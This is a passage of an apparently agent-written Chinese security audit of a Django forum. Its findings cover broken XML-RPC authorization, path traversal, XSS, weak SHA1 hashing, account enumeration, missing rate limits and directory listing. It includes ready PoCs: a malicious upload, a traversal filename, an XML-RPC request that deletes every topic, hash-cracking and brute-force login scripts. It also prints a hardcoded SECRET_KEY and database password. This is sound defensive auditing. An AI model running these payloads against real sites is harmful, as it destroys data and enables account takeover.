    1. 上传的 form 中文件的 name = 'single_file'
    '''

    if req.method != 'POST':
        return HttpResponse("Just for POST a single file")

    f = req.FILES['single_file'] #req.FILES.values()[0]
```

`app/ylab/views.py:30`

```python
    url = '/ydata/attachement/3'
    attachment = req.FILES.values()[0]
    innerHTML = u'<span><a href="%s">%s</a>， %s， <a href="%s/delete">删除</a></span>' % (url, attachment.name, attachment.size, url)
```

**动态观察**

GET /lab/time -> 200，返回『datetime.datetime(2026, 12, 31, 1, 35, 34, 47569)<script type="text/javascript">parent.ajax_callback(0);parent.createUploadForm()</script>』，证明 /lab/ 路由系统无鉴权直接可达（ylab.views.time 与 upload_single_file 在同一模块、同样无装饰器）。POST /lab/uploadsf 未执行（工具仅允许只读 GET）。

**漏洞验证 PoC**

场景 A — 匿名上传（/lab/uploadsf，完全无鉴权）：
```
POST /lab/uploadsf HTTP/1.1
Content-Type: multipart/form-data; boundary=---x

------x
Content-Disposition: form-data; name="f"; filename="x.html"

<script>alert(document.cookie)</script>
------x--
```
视图直接用 `req.FILES.values()[0]` 取文件并把 `attachment.name` 拼入返回 HTML（无转义，可造 XSS）。

场景 B — 文件名路径穿越（/ydata/uploadsf/<topic_id>/，需任意登录账号）：
```
filename = "../../../../tmp/pwned"
```
代码：`local_name = str(id) + '-' + str(req.user.id) + '-' + f.name` 后 `open(save_path, 'wb+')`，未调用 os.path.basename，`../` 不被过滤，保存路径可超出 MEDIA_ROOT/ydata/attachments。
（本环境 http_probe 仅允许只读 GET，故上传未实际执行。）

**验证效果**（⚠️ 部分验证，方法: 代码审查（read_file: ylab/views.py 全文、ydata/views.py:31-98、ylab/urls.py）+ http_probe 只读 GET 验证 /lab/ 路由系统无鉴权可达）

http_probe: GET /lab/time -> 200 并返回 Python repr 时间 + 内联 <script>，证实 /lab/ 下视图无任何认证拦截；ylab.views.upload_single_file 与 time 在同一模块、同样无装饰器。未执行文件上传（http_probe 仅支持只读 GET/HEAD）。

![说明：本环境未提供浏览器截图工具；此路径指向 http_probe 只读响应的文本证据记录（内容见 observed），非浏览器截图。](evidence/F-010_lab_time_http_probe.txt)

验证记录: `http_probe 记录：GET /lab/time -> 200（含内联 JS 响应）`

**复核意见**（— 未复核）: 复核环节未覆盖该发现

---

### F-011 · XML-RPC 只验身份不验权限：任意注册用户可 delete_all_topic 清空全站（ASVS V4.1.3） `[high]`

- 类别: `access_control` · CWE: `CWE-862` · 置信度: `high`
- 复核: — 未复核
- 前置条件: 仅需一个已激活的普通账号（is_active=True）；XML-RPC 路由 /xmlrpc/ 已对外暴露（已实测 200）。

**问题描述**

XML-RPC 接口实现了身份验证与授权的分离失效：has_auth() 只要 authenticate() 返回非 None 就放行，完全忽略 is_active、is_staff 与 has_perm（连未激活账号都能过，因为 ModelBackend.authenticate 不检查 is_active）；在此基础上 delete_all_topic 对任意可认证用户开放且直接 `Topic.objects.all().delete()`，delete_topic / edit_topic 也不校验 topic.user 是否请求者本人。查询类方法（get_recent_topics / get_categories / get_topic）同样不检查 Catalog.has_access。

- **输入来源 (source)**: XML-RPC 请求体中的 user/passwd 参数与 postid（无任何角色/归属校验）
- **危险点 (sink)**: lib/ylinux_xmlrpc.py 的 has_auth() 仅判 authenticate() 非 None，delete_all_topic / delete_topic / edit_topic 无任何授权校验
- **影响 (impact)**: 任意注册用户可通过一个 XML-RPC 请求清空全站所有主题与回复（delete_all_topic），或任意删除/编辑他人主题，无需任何权限；delete_topic/edit_topic 均无归属校验，new_topic 未校验 catalog 可见性与发帖权限，get_recent_topics/get_categories 绕过 Catalog.groups。
- **修复建议**: has_auth 应返回 user 对象并依次校验 is_active、is_staff；delete_all_topic 要求 is_superuser 或专用权限（如 ydata.delete_catalog）；delete_topic/edit_topic 校验 topic.user == user 或 has_perm('ydata.edit_topic')；new_topic 校验 catalog.has_access 与发帖权限；为 XML-RPC 加请求节流与审计日志；并在 XMLRPC_DEBUG 为 True 时绝不可打到生产。

**代码证据**

`lib/ylinux_xmlrpc.py:39`

```python
def has_auth(user, passwd):

    user = authenticate(username=user, password=passwd)
    if user is not None:
        return True
    else:
        return False
```

`lib/ylinux_xmlrpc.py:60`

```python
def delete_all_topic(user, passwd):
    '''delete all topic'''
    if not has_auth(user, passwd):
        raise Fault(-1, "Authentication Failure")

    try:
        Topic.objects.all().delete()
        return True
    except:
        raise Fault(-1, "delete all topics failed")
```

`lib/ylinux_xmlrpc.py:47`

```python
def delete_topic(id, user, passwd):
    '''delete one topic'''
    if not has_auth(user, passwd):
        raise Fault(-1, "Authentication Failure")

    try:
        topic = Topic.objects.get(pk=id)
        topic.posts.all().delete()
        topic.delete()
        return True
    except:
        raise Fault(-1, "delete one topic failed")
```

`lib/ylinux_xmlrpc.py:168`

```python
def edit_topic(postid, user, passwd, struct, publish):
    '''Edit one topic'''
    if not has_auth(user, passwd):
        raise Fault(-1, "Authentication Failure")

    try:
        topic = Topic.objects.get(pk=postid)
        if struct.has_key('title'):
            topic.name = st(struct['title'], 'utf-8')
```

`settings.py:164`

```python
XMLRPC_METHODS = (
    ('ylinux_xmlrpc.delete_topic', 'delete_topic'),
    ('ylinux_xmlrpc.delete_all_topic', 'delete_all_topic'),
```

**动态观察**

GET /xmlrpc/ -> 200，页面标题『XML-RPC Service』，返回方法列表页面（XMLRPC_DEBUG=True 下 handle_xmlrpc 的 else 分支将 system_listMethods 渲染为 xmlrpc_get.html）。结合 settings.py:164-174 的 XMLRPC_METHODS 注册，delete_topic / delete_all_topic 已对外暴露。

**漏洞验证 PoC**

1) 注册任意账号（nobody/nobodypass）并登录等效。
2) 删除全站主题：
```
POST /xmlrpc/ HTTP/1.1
Content-Type: text/xml

<?xml version="1.0"?>
<methodCall>
  <methodName>delete_all_topic</methodName>
  <params>
    <param><value>nobody</value></param>
    <param><value>nobodypass</value></param>
  </params>
</methodCall>
```
预期返回 `<boolean>1</boolean>`，数据库 Topic 表被清空。

3) 删除单个他人主题（无需知道发布者）：
```xml
<methodName>delete_topic</methodName>
<params><param><value>12</value></param>
  <param><value>nobody</value></param><param><value>nobodypass</value></param></params>
```
4) 枚举可用方法（已实际验证可达）：
```
GET /xmlrpc/  -> 200，返回 xmlrpc_get.html 方法列表页
```

**验证效果**（⚠️ 部分验证，方法: 代码审查（read_file: lib/ylinux_xmlrpc.py 全文 252 行；settings.py:161-177 XMLRPC_METHODS；account/backends.py:19-25 确认 authenticate 不校验 is_active）+ http_probe 只读确认 /xmlrpc/ 端点公开可达）

http_probe: GET /xmlrpc/ -> 200，页面含『XML-RPC Service』标题与方法列表渲染（handle_xmlrpc 的 else 分支）。未执行 XML-RPC POST（工具仅允许只读 GET/HEAD，且 delete_all_topic 会清空数据）。

![说明：本环境未提供浏览器截图工具；此路径指向 http_probe 只读响应的文本证据记录（内容见 observed），非浏览器截图。](evidence/F-011_xmlrpc_get_http_probe.txt)

验证记录: `http_probe 记录：GET /xmlrpc/ -> 200，标题『XML-RPC Service』`

**复核意见**（— 未复核）: 复核环节未覆盖该发现

---

### F-012 · XML-RPC 明文口令参数传输与落盘，且仓库硬编码数据库口令/SECRET_KEY（ASVS V2.4.4） `[high]`

- 类别: `authentication` · CWE: `CWE-798` · 置信度: `high`
- 复核: — 未复核
- 前置条件: 需能观察网络流量、读取 FastCGI/Apache 日志、或读取仓库。

**问题描述**

凭据以明文形式传输与记录：1) XML-RPC 接口（/xmlrpc/）所有 8 个方法把用户口令作为明文参数置于 XML 请求体中，而官方客户端 scripts/ylinux-client.py 默认目标为 http://ylinux.org/xmlrpc/（非 HTTPS），命令行也以 -p <passwd> 传口令；2) settings.py 中 XMLRPC_DEBUG=True，lib/django_xmlrpc/views.py:82-83 于是在每次 XML-RPC POST 时 `print request.raw_post_data`，把含明文口令的完整请求体写进 FastCGI/Apache 标准输出日志；3) 仓库内硬编码了数据库口令 PASSWORD='123456' 与 SECRET_KEY，后者同时用于会话 pickle 的完整性校验。

- **输入来源 (source)**: XML-RPC 请求体中的 user/passwd 参数、settings.py 中的数据库口令与 SECRET_KEY
- **危险点 (sink)**: lib/ylinux_xmlrpc.py 各方法以 user/passwd 位置参数接入口令；lib/django_xmlrpc/views.py:82-83 在 XMLRPC_DEBUG 下 print 原始请求体
- **影响 (impact)**: 口令在 XML-RPC 上逐次明文传输（官方客户端脚本硬编码 http://），一旦链路可监听、代理记录、或 FastCGI 日志/标准输出落盘，即泄露用户口令；叠加 XMLRPC_DEBUG=True 使含口令的原始请求体被 print 到日志/终端，形成口令落盘。同时仓库内的数据库口令与 SECRET_KEY 硬编码。
- **修复建议**: XML-RPC 改用 HTTPS 强制传输，并用不可回放的令牌（或至少摘要/签名认证）；关闭 XMLRPC_DEBUG 并删除 `print request.raw_post_data` 这类含凭据的输出；从代码库移除数据库口令与 SECRET_KEY，改为环境变量/密钥管理；立即轮换已泄露的口令与 SECRET_KEY。

**代码证据**

`lib/django_xmlrpc/views.py:81`

```python
    if request.method == "POST":
        if DEBUG:
            print request.raw_post_data
        try:
            response = HttpResponse(content_type='text/xml')
            response.write(
                xmlrpcdispatcher._marshaled_dispatch(request.raw_post_data))
            if DEBUG:
                print response
            return response
```

`settings.py:42`

```python
DATABASES = {
    'default': {
        # 可选数据库: postgresql_psycopg2 postgresql mysql sqlite3 oracle
        #'ENGINE': 'django.db.backends.mysql',
        'ENGINE': 'django.db.backends.sqlite3',
        'NAME': 'ylinux',
        'USER': 'ylinux',
        'PASSWORD': '123456',
```

`settings.py:79`

```python
SECRET_KEY = 'c#0cz^i$lyr6*b*xe-t@0tqc_c3dnju=+c1lk^k7(r^7lhz$g@'
```

`scripts/ylinux-client.py:14`

```python
YLINUX_XMLRPC = os.environ.get('YLINUX_XMLRPC', "http://ylinux.org/xmlrpc/")
# devel URL
#YLINUX_XMLRPC = os.environ.get('YLINUX_XMLRPC', "http://127.0.0.1:8000/xmlrpc/")
```

`settings.py:161`

```python
# XML-RPC Public interface for YLinux
XMLRPC_DEBUG=True
```

**动态观察**

GET /xmlrpc/ -> 200，页面标题『XML-RPC Service』（XMLRPC_DEBUG=True 下的方法列表页）；结合 lib/django_xmlrpc/views.py:81-87，任何 POST 请求体会在 DEBUG 时被 `print request.raw_post_data`，而此时数据体就是含明文 user/passwd 的 XML。

**漏洞验证 PoC**

1) XML-RPC 明文口令（方法签名已由代码确认）：
```
POST /xmlrpc/ HTTP/1.1
Content-Type: text/xml

<?xml version="1.0"?>
<methodCall>
  <methodName>metaWeblog.getRecentPosts</methodName>
  <params>
    <param><value>0</value></param>
    <param><value>alice</value></param>
    <param><value>PLAINTEXT_PASSWORD</value></param>
    <param><value>5</value></param>
  </params>
</methodCall>
```
请求体本身就是含明文口令的 XML，经 http:// 发送，且服务端 `print request.raw_post_data` 将完整口令写进日志。
2) 已实测 `GET /xmlrpc/ -> 200` 确认端点与方法列表存在（未发含口令的 POST，工具仅允许只读）。
3) 官方客户端脚本写死 `http://ylinux.org/xmlrpc/`，命令例：`ylinux-client.py -u alice -p PLAINTEXT_PASSWORD -l`。
4) 同时仓库硬编码 `PASSWORD: '123456'`（settings.py:49）与 SECRET_KEY（settings.py:79），后者又作为会话 cookie 的完整性密钥（sessions/backends/base.py:89），泄露即可配合 pickle 反序列化伪造会话。

**验证效果**（⚠️ 部分验证，方法: 代码审查（read_file: lib/ylinux_xmlrpc.py、lib/django_xmlrpc/views.py:73-92、settings.py:42-49/79/162、scripts/ylinux-client.py:14）+ http_probe 只读确认端点可达）

http_probe: GET /xmlrpc/ -> 200，页面标题『XML-RPC Service』。代码确认 XMLRPC_DEBUG=True 且 POST 分支含 `print request.raw_post_data`；客户端脚本默认 http://ylinux.org/xmlrpc/；settings.py:49 PASSWORD='123456'、:79 SECRET_KEY 硬编码。未向目标发送含口令的 XML-RPC POST（工具仅允许只读 GET）。

![说明：本环境未提供浏览器截图工具；此路径指向 http_probe 只读响应的文本证据记录（内容见 observed），非浏览器截图。](evidence/F-012_xmlrpc_plaintext_http_probe.txt)

验证记录: `http_probe 记录：GET /xmlrpc/ -> 200『XML-RPC Service』`

**复核意见**（— 未复核）: 复核环节未覆盖该发现

---

### F-001 · 密码使用单轮 SHA1 + 5 位低熵盐（盐源自 random.random）存储（ASVS V2.4.1） `[medium]`

- 类别: `authentication` · CWE: `CWE-521` · 置信度: `high`
- 复核: — 未复核
- 前置条件: 需要攻击者先获得口令哈希（例如通过 DEBUG=True 暴露的调试页/错误页或数据库备份）。

**问题描述**

自研 User.set_password 把口令存为 'sha1$<salt>$<hex>'，其中哈希函数是单轮 SHA1（get_hexdigest 的 sha1 分支，快哈希，非 bcrypt/scrypt/PBKDF2/argon2），盐仅取 5 个十六进制字符（16^5≈100 万取值），且盐来源于 Python 的 random.random()（Mersenne Twister，可预测、非 CSPRNG）。这使得数据库/备份一旦泄露，口令可被 GPU 以极高速度批量爆破；该哈希格式没有任何迭代成本，与 ASVS V2.4.1 要求的慢哈希 + 够长盐 + CSPRNG 盐相违背。此外 check_password 仍保留旧的『无 $ 的裸 md5 口令』兼容分支，说明系统中还可能存在无盐 MD5 口令。

- **输入来源 (source)**: 用户提交的口令（注册表单、SetPasswordForm、admin 添加用户等所有走 set_password 的路径）
- **危险点 (sink)**: app/account/models.py: User.set_password / get_hexdigest(algorithm='sha1') / check_password
- **影响 (impact)**: 口令库泄露后，普通强度口令可在数分钟至数小时内被离线破解，攻击者可进一步登录用户账户（含 is_staff 后台账户）或复用口令攻击其它站点。
- **修复建议**: 改用 Django 内置的 make_password/check_password（默认 PBKDF2-SHA256，可升级 argon2/bcrypt），至少 PBKDF2-SHA256 且迭代次数按当前推荐；盐使用 os.urandom/secrets 生成且不小于 128 bit；彻底移除无盐 MD5 兼容分支并对存量口令做在线重哈希升级。

**代码证据**

`app/account/models.py:50`

```python
def get_hexdigest(algorithm, salt, raw_password):
    """根据 algorithm,salt,raw_password 参数返回加密后的密码字符串。
    支持 'md5', 'sha1' 和 'crypt' 三种加密算法。
    """
    raw_password, salt = smart_str(raw_password), smart_str(salt)
    if algorithm == 'crypt':
        try:
            import crypt
        except ImportError:
            raise ValueError('当前环境不支持 "crypt" 加密算法！')
        return crypt.crypt(raw_password, salt)

    if algorithm == 'md5':
        return md5_constructor(salt + raw_password).hexdigest()
    elif algorithm == 'sha1':
        return sha_constructor(salt + raw_password).hexdigest()
```

`app/account/models.py:228`

```python
    def set_password(self, raw_password):
        "设置密码"
        import random
        algo = 'sha1'
        salt = get_hexdigest(algo, str(random.random()), str(random.random()))[:5]
        hsh = get_hexdigest(algo, salt, raw_password)
        self.password = '%s$%s$%s' % (algo, salt, hsh)
```

`app/account/models.py:236`

```python
    def check_password(self, raw_password):
        """
        Returns a boolean of whether the raw_password was correct. Handles
        encryption formats behind the scenes.
        """
        # Backwards-compatibility check. Older passwords won't include the
        # algorithm or salt.
        if '$' not in self.password:
            is_correct = (self.password == get_hexdigest('md5', '', raw_password))
            if is_correct:
                # Convert the password to the new, more secure format.
                self.set_password(raw_password)
                self.save()
            return is_correct
        return check_password(raw_password, self.password)
```

`app/account/models.py:70`

```python
def check_password(raw_password, enc_password):
    """
    Returns a boolean of whether the raw_password was correct. Handles
    encryption formats behind the scenes.
    """
    algo, salt, hsh = enc_password.split('$')
    return hsh == get_hexdigest(algo, salt, raw_password)
```

**漏洞验证 PoC**

1) 代码审查：`User.set_password` 明文可见 `algo = 'sha1'` 与 `salt = get_hexdigest(algo, str(random.random()), str(random.random()))[:5]`，`get_hexdigest('sha1', ...)` 只做一次 `sha1(salt+password).hexdigest()`，无迭代因子。
2) 假设取得一份用户记录（如通过 DEBUG=True 的调试页/备份文件），口令列为 `sha1$ab12c$0f3...`。
3) 离线爆破伪代码：
```python
import hashlib
enc = 'sha1$ab12c$0f3...'
algo, salt, hsh = enc.split('$')
for cand in wordlist:
    if hashlib.sha1(salt + cand).hexdigest() == hsh:
        print('cracked', cand); break
```
单轮 SHA1 在 GPU 上可达每秒数十亿次；5 位十六进制盐虽使预计算表空间放大 1,048,576 倍，但盐随记录一起泄露，按记录逐一爆破不受影响。
4) 另注：`check_password` 对不含 `$` 的旧记录直接做 `md5('' + raw_password)` 比对（无盐 MD5），该类记录可直接查公开彩虹表。

**验证效果**（— 未执行，方法: 仅代码审查（read_file 逐行核实 app/account/models.py:50-76、228-250；settings.py 确认 AUTHENTICATION_BACKENDS 指向自研 ModelBackend，未使用 django.contrib.auth 的 PBKDF2 实现））

未执行运行时验证。代码事实：`get_hexdigest` 仅支持 md5/sha1/crypt 三种单轮算法；`set_password` 固定 algo='sha1'，盐为 `random.random()` 派生的 5 字符 hexdigest 切片；未发现任何 iterations/rounds 参数或 bcrypt/argon2/pbkdf2 引用。

**复核意见**（— 未复核）: 复核环节未覆盖该发现

---

### F-003 · 登录/注册/密码重置响应区分账户存在与激活状态（ASVS V2.5.3） `[medium]`

- 类别: `authentication` · CWE: `CWE-287` · 置信度: `high`
- 复核: — 未复核
- 前置条件: 无（匿名可访问）；需能发送 POST 请求（本环境 http_probe 仅允许只读 GET/HEAD，故未执行 POST 验证）。

**问题描述**

多个认证端点向未认证用户泄露账户存在性：1) password_reset_request 对不存在邮箱返回 NOT_EXIST_EMAIL『该 Email 还未注册用户』，对存在邮箱返回『重置密码链接已经发送』；2) request_register 区分『重复申请』与『该用户已经成功加入 YLinux』；3) 登录流程区分『用户名或密码不正确』与『此账户未激活！』（以及 HTTP 403 HttpResponseForbidden）；ajax_login 同样以 403 与错误文案区分未激活。攻击者可无成本批量枚举站点邮箱与已激活账户名单。

- **输入来源 (source)**: 用户输入的 email / username 请求参数
- **危险点 (sink)**: account.views.password_reset_request / request_register / login / ajax_login 的分支返回不同文案与状态码（403 vs 表单错误）
- **影响 (impact)**: 攻击者可批量枚举站点注册邮箱/用户名是否存在以及是否已激活，为定向口令爆破、钓鱼、密码重置攻击（结合 F-002 的 20 bit 令牌枚举）提供精确目标列表；同时泄露社区成员名单。
- **修复建议**: 所有失败分支统一返回同一通用文案与同一状态码（如『如果该邮箱已注册，我们已发送一封邮件』），不在响应中区分用户不存在/未激活/密码错误；登录失败统一提示『用户名或密码不正确』，未激活状态仅在邮件通知中告知；并加枚举频率限制。

**代码证据**

`templates/account/password_reset_request.html:5`

```python
{% if NOT_EXIST_EMAIL %}
<h2> 此邮件未被注册： {{ email }}</h2>
<p>原因： {{ REASON }}</p>
<p>如有疑问请联系管理员： ylinux.admin@gmail.com</p>
{% endif %}

{% if EMAIL_SENT %}
<h2> 重置密码链接已经发送到邮件： {{ email }} </h2>
{% endif %}
```

`app/account/views.py:176`

```python
        try:
            user = User.objects.get(email=email)
        except User.DoesNotExist:
            return {'NOT_EXIST_EMAIL':True, 'email':email,
                    'REASON':'该 Email 还未注册用户 ！'}
```

`app/account/views.py:71`

```python
        try:
            register = Register.objects.get(email=email)
            return {'ALREADY_USED_EMAIL':True, 'email':email,
                    'REASON':'不要使用同一个 Email 重复申请注册！'}
        except Register.DoesNotExist:
            pass

        try:
            user = User.objects.get(email=email)
            return {'ALREADY_USED_EMAIL':True, 'email':email,
                    'REASON':'该用户已经成功加入 YLinux ！'}
        except User.DoesNotExist:
            pass
```

`app/account/forms.py:83`

```python
        if username and password:
            self.user_cache = authenticate(username=username, password=password)
            if self.user_cache is None:
                raise forms.ValidationError("用户名或者密码不正确，注意区分大小写！")
            elif not self.user_cache.is_active:
                #raise forms.ValidationError(_("This account is inactive."))
                raise forms.ValidationError('此账户未激活！')
```

`app/account/views.py:33`

```python
            if user is not None:
                if user.is_active:
                    login(request, user)
                    if request.session.test_cookie_worked():
                        request.session.delete_test_cookie()
                        return HttpResponseRedirect(request.session.get('login_redirect_url','/') or '/')
                else:
                    return HttpResponseForbidden(u'用户未被激活，请联系管理员： ylinux.admin@gmail.com')
```

**漏洞验证 PoC**

场景 A — 邮箱枚举（密码重置申请）：
```
POST /account/password/reset/    email=exist@example.com
  -> 页面显示『重置密码链接已经发送到邮件： exist@example.com』
POST /account/password/reset/    email=nobody@example.com
  -> 页面显示『此邮件未被注册： nobody@example.com』（NOT_EXIST_EMAIL 分支）
```
场景 B — 用户名/激活状态枚举（登录表单）：
```
POST /account/login/  username=nobody&password=x
  -> 表单错误：用户名或者密码不正确，注意区分大小写！
POST /account/login/  username=real_but_inactive&password=x
  -> 表单错误：此账户未激活！ 或直接 HTTP 403『用户未被激活，请联系管理员：ylinux.admin@gmail.com』
```
场景 C — 注册邮箱枚举（GET 页面已核实存在，表单位于 templates/account/request_register.html:23-26）：对已申请过的邮箱返回『不要使用同一个 Email 重复申请注册！』，对已注册用户返回『该用户已经成功加入 YLinux ！』，对全新邮箱则发送邮件。

**验证效果**（— 未执行，方法: 代码审查（read_file：account/views.py 全文、account/forms.py:79-96、templates/account/password_reset_request.html、request_register.html、login.html）+ http_probe 只读验证入口存在）

http_probe：GET /account/login/ -> 200（表单 action=/account/login/，method=post，无 csrf_token）；GET /account/password/reset/ -> 200（含 email 输入框）；GET /account/register/<payload>/ -> 403『错误的 Key』（账号激活端点存在）。未执行 POST 验证（http_probe 工具仅允许只读 GET/HEAD，POST 为写入类请求），因此分叉文案由代码核实：views.py:176-180 返回 NOT_EXIST_EMAIL 分支，views.py:71-83 返回两种不同 REASON，forms.py:86-89 抛出两种不同 ValidationError，views.py:40 与 244 返回 403 文案。

**复核意见**（— 未复核）: 复核环节未覆盖该发现

---

### F-005 · 登录与 AJAX 登录接口无速率限制/账户锁定，可无限速爆破（ASVS V2.1.7） `[medium]`

- 类别: `authentication` · CWE: `CWE-306` · 置信度: `high`
- 复核: — 未复核
- 前置条件: 需存在弱口令账户；需能发送大量请求。

**问题描述**

站内登录入口（/account/login/ajax/、/account/login/、/admin/login/）均无任何速率限制、失败计数、账户锁定或验证码，也无响应延时。ajax_login 甚至不校验 is_active、不要求 test cookie，直接 POST 即可无限次尝试口令；admin 后台登录同样无限制。

- **输入来源 (source)**: 请求 POST 参数 username/password
- **危险点 (sink)**: account.views.ajax_login / admin.views.login 的认证判定路径（无频率限制、无失败计数、无延时）
- **影响 (impact)**: 攻击者可不限速地对任意账号进行在线口令爆破（结合 F-001 的弱哈希、F-003 的账户枚举可获得有效用户名），且 admin.views.login 同样无限流，可被爆破以获得 is_staff 后台权限。
- **修复建议**: 引入登录频率限制（按 IP + 用户名，如 django-axes 或缓存计数）；失败 N 次后临时锁定/递增延时；引入验证码；记录并告警异常登录尝试；统一失败响应并加固定延时。

**代码证据**

`app/admin/views.py:48`

```python
@render_to('admin/login.html')
def login(request):

    if request.method == "POST":
        form = AuthenticationForm(data=request.POST)
        if form.is_valid():
            username = form.cleaned_data["username"]
            password = form.cleaned_data["password"]
            from account import authenticate,login
            user = authenticate(username=username, password=password)
            if user is not None and user.is_active and user.is_staff:
                login(request, user)
                if request.session.test_cookie_worked():
                    request.session.delete_test_cookie()
                return HttpResponseRedirect(request.session.get('previous_url','/'))

    else:
        request.session['previous_url'] = request.META.get('HTTP_REFERER', '/')
        form = AuthenticationForm(request)

    # 登录失败，或者第一次登录，都会到这里。form可以定制很多值
    request.session.set_test_cookie()
    return {'title':'登录','form': form,}
```

`app/account/views.py:227`

```python
@render_to("account/ajax_login.html")
def ajax_login (request):

    if request.method != "POST":
        return HttpResponse("ajax_login: Just for POST!")

    username = request.POST.get("username", None)
    password = request.POST.get("password", None)
    from account import authenticate,login
    user = authenticate(username=username, password=password)
```

`app/account/backends.py:19`

```python
    def authenticate(self, username=None, password=None):
        try:
            user = User.objects.get(username=username)
            if user.check_password(password):
                return user
        except User.DoesNotExist:
            return None
```

**动态观察**

GET /account/login/ajax/ -> 200 正文『ajax_login: Just for POST!』，该端点完全不对请求来源/频率做任何限制，且响应不含任何限流头；GET /account/login/ -> 200 登录表单（无 csrf_token、无验证码字段）。

**漏洞验证 PoC**

1) 代码审查：`admin.views.login`、`account.views.ajax_login`、`account.views.login` 均直接调用 `authenticate()`；全库搜索 `ratelimit|rate_limit|failed_attempt|lockout|captcha|throttle` 零命中；User 模型无 failed_attempts / locked_until 字段（`last_login` 仅在成功登录时写入，且被 auto_now 覆盖）。
2) 爆破复现（概念，本环境未执行写入请求以避破坏）：
```python
import requests
for pw in open('top1000.txt').read().split():
    r = requests.post('http://target/account/login/ajax/',
                      data={'username':'admin','password':pw})
    if '用户名或密码错误' not in r.text:
        print('HIT', pw); break
```
`ajax_login` 在 GET 已实测返回 200（动态证据），POST 分支无限流。
3) 另一侧面：`admin.views.login`（已列为证据）同样无频率限制、无 CSRF 校验，可自动化爆破获取 is_staff。

**验证效果**（— 未执行，方法: 代码审查（read_file: admin/views.py:48-70、account/views.py:227-236、account/backends.py:19-25；全库 search ratelimit/rate_limit/failed_attempt/lockout/captcha/throttle 零命中）+ http_probe 只读确认端点存在）

search: `ratelimit|rate_limit|failed_attempt|lockout|captcha|throttle` 全库零命中；`last_login` 仅在登录成功时写入（account/__init__.py:63），无失败计数。http_probe: GET /account/login/ajax/ -> 200『ajax_login: Just for POST!』；GET /account/login/ -> 200（表单无验证码）。未执行爆破（属负载行为，且 http_probe 仅允许 GET/HEAD）。

**复核意见**（— 未复核）: 复核环节未覆盖该发现

---

### F-007 · DEBUG=True + static.serve(show_indexes=True)：匿名目录列举，主题源稿可直接下载（ASVS V4.4.2） `[medium]`

- 类别: `access_control` · CWE: `CWE-284` · 置信度: `high`
- 复核: — 未复核
- 前置条件: 无（匿名可访问，仅需知道 /ymedia/ 路径）。

**问题描述**

settings.py 中 DEBUG=True，urls.py 仅在 DEBUG 时注册 django.views.static.serve(document_root=MEDIA_ROOT, show_indexes=True)，导致 /ymedia/ 及其子目录可被匿名目录列举。实测 /ymedia/ydata/topics/ 直接列出 41 个主题文件（1.src–20.src 与 1.html–20.html），而主题正文本应受 Catalog.groups 组可见性与 hidden/recycled 标志控制。附件目录在测试环境尚不存在，但 upload_single_file 会将上传文件写入 MEDIA_ROOT/ydata/attachments，一旦有上传即可被同样列举。

- **输入来源 (source)**: URL 路径 /ymedia/ydata/topics/ 与 /ymedia/ydata/topics/<id>.src
- **危险点 (sink)**: urls.py:59-63 仅在 DEBUG=True 时注册的 django.views.static.serve(show_indexes=True) + settings.py:18 DEBUG=True
- **影响 (impact)**: 匿名用户可完整列举并下载全站主题正文源稿（.src）与渲染稿（.html），绕过 wiki 页面层的访问控制（包括 hidden / recycled 状态的主题与带 Catalog.groups 限制的目录）；同时泄露 MEDIA_ROOT 内部文件结构，为后续攻击（定位上传目录、除错页路径）提供情报。
- **修复建议**: 生产环境设 DEBUG=False 并从 urlpatterns 中移除 django.views.static.serve 路由；静态文件交由前端 Web 服务器提供且对 /ymedia/ydata/ 禁止目录列举（Apache Options -Indexes，该路径在 .htaccess 中已有直出规则需同步收紧）；主题正文与附件不应放在可直接访问的媒体根下，或应通过带鉴权的视图代理下发。

**代码证据**

`urls.py:59`

```python
if (settings.DEBUG):
    urlpatterns += patterns ('',
        (r'^ymedia/(?P<path>.*)$', 'django.views.static.serve',
         {'document_root': settings.MEDIA_ROOT, 'show_indexes': True}),
    )
```

`settings.py:18`

```python
DEBUG = True
```

`settings.py:74`

```python
MEDIA_ROOT = PROJECT_ROOT+'/ymedia/'
MEDIA_URL = '/ymedia/'
```

`settings.py:98`

```python
MIDDLEWARE_CLASSES = (
    'django.middleware.common.CommonMiddleware',
#    'django.contrib.sessions.middleware.SessionMiddleware',
#    'django.contrib.auth.middleware.AuthenticationMiddleware',
    'ylinux.app.sessions.middleware.SessionMiddleware',
    'ylinux.app.account.middleware.AuthenticationMiddleware',
)
```

**动态观察**

GET /ymedia/ -> 200，正文为『Index of /』并列出 robots.txt / bbs/ / themes/ / images/ / js/ / 1g1gasset/ / ydata/；GET /ymedia/ydata/ -> 200『Index of ydata/』列出 topics/；GET /ymedia/ydata/topics/ -> 200『Index of ydata/topics/』列出 41 个文件，包括 1.src–20.src 与 1.html–20.html。全部为未登录状态的 200 响应。

**漏洞验证 PoC**

只需浏览器/curl 访问（已在本次审计中实际执行）：
```
GET /ymedia/                    -> 200  Index of / （列出 bbs/, themes/, images/, js/, ydata/ ...）
GET /ymedia/ydata/              -> 200  Index of ydata/ （列出 topics/）
GET /ymedia/ydata/topics/       -> 200  Index of ydata/topics/
     -> 列出 1.src ... 20.src 与 1.html ... 20.html（共 41 项）
```
随后直接下载：
```
GET /ymedia/ydata/topics/1.src    -> 200，返回主题的 Markdown 源稿原文
GET /ymedia/ydata/topics/1.html   -> 200，返回渲染后的 HTML
```
无需登录、无需任何参数，也不受 Catalog.groups 组可见性限制。

**验证效果**（✅ 已验证，方法: http_probe 实际只读 GET 探测（未登录、无任何凭据））

GET /ymedia/ -> 200，标题『Index of /』，链接 robots.txt、bbs/、themes/、images/、js/、1g1gasset/、ydata/；GET /ymedia/ydata/ -> 200『Index of ydata/』仅含 topics/；GET /ymedia/ydata/topics/ -> 200『Index of ydata/topics/』列出 1.src..20.src 与 1.html..20.html 共 41 个可下载链接。

验证记录: `http_probe 记录：/ymedia/、/ymedia/ydata/、/ymedia/ydata/topics/ 三个 200 目录列表响应`

**复核意见**（— 未复核）: 复核环节未覆盖该发现

---

### F-013 · 注册/重置密码 Key 错误页反射型 XSS（ASVS V2.5.3 相关，CWE-79） `[medium]`

- 类别: `xss` · CWE: `CWE-79` · 置信度: `high`
- 复核: — 未复核
- 前置条件: 无需登录；仅需受害者点击链接。URL 路由为 `(?P<key>.+)` 无字符集限制，payload 直接进 URL 即可。

**问题描述**

